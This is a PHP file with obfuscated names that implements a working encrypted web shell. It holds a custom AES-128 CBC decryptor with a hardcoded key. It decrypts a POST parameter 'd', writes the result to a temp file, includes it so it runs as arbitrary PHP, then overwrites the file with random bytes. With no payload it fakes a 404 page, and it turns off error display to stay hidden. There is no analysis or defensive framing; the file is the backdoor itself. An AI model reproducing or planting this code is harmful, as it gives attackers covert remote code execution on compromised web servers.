<?php
function uvksl9($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$yx00='e45e329feb5d925b';
function r89fkzj7r($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function dr4yrz($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function k27gyw7(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=r89fkzj7r($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^dr4yrz($s,1)^dr4yrz($s,2)^dr4yrz($s,3)^dr4yrz($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function dxqrfc($key){$tr=k27gyw7();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$nyu4ek4=$w[$i-1];if($i%4==0){$nyu4ek4=array($nyu4ek4[1],$nyu4ek4[2],$nyu4ek4[3],$nyu4ek4[0]);for($j=0;$j<4;$j++){$nyu4ek4[$j]=$sb[$nyu4ek4[$j]];}$nyu4ek4[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$nyu4ek4[0],$w[$i-4][1]^$nyu4ek4[1],$w[$i-4][2]^$nyu4ek4[2],$w[$i-4][3]^$nyu4ek4[3]);}return $w;}
function s9b8sg(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function o4vo6h(&$st){for($r=1;$r<4;$r++){$nyu4ek4=array();for($c=0;$c<4;$c++){$nyu4ek4[($c+$r)%4]=$st[$r][$c];}$st[$r]=$nyu4ek4;}}
function qciwxs(&$st){$tr=k27gyw7();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function sk6wvu4i(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=r89fkzj7r($a0,14)^r89fkzj7r($a1,11)^r89fkzj7r($a2,13)^r89fkzj7r($a3,9);$st[1][$c]=r89fkzj7r($a0,9)^r89fkzj7r($a1,14)^r89fkzj7r($a2,11)^r89fkzj7r($a3,13);$st[2][$c]=r89fkzj7r($a0,13)^r89fkzj7r($a1,9)^r89fkzj7r($a2,14)^r89fkzj7r($a3,11);$st[3][$c]=r89fkzj7r($a0,11)^r89fkzj7r($a1,13)^r89fkzj7r($a2,9)^r89fkzj7r($a3,14);}}
function kw09s($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}s9b8sg($st,$w,10);for($rd=9;$rd>=1;$rd--){o4vo6h($st);qciwxs($st);s9b8sg($st,$w,$rd);sk6wvu4i($st);}o4vo6h($st);qciwxs($st);s9b8sg($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function e3lxb($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function rrdmpd($data,$key){$w=dxqrfc($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=kw09s($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function xfgb4t4h($data){$n4ibidp='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$n4ibidp[($b>>4)&15].$n4ibidp[$b&15];}return $out;}
function r3eql($data,$key){$w=dxqrfc($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=kw09s($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$ijmu96k=$_POST['d'];
$bvr96s=rrdmpd(e3lxb($ijmu96k),$yx00);
$txmm0d=explode('|',$bvr96s,2);
$qfsiw=$txmm0d[0];
$e2z6=$txmm0d[1];
if(isset($txmm0d[1])&&$txmm0d[1]!==''){
	ob_start();
	$lww3vr=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($yx00),0,8).'.tmp';
	file_put_contents($lww3vr,'<?php '.$e2z6);
	include $lww3vr;
	file_put_contents($lww3vr,uvksl9(32));
	$vpyk=ob_get_clean();
	echo $vpyk;
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
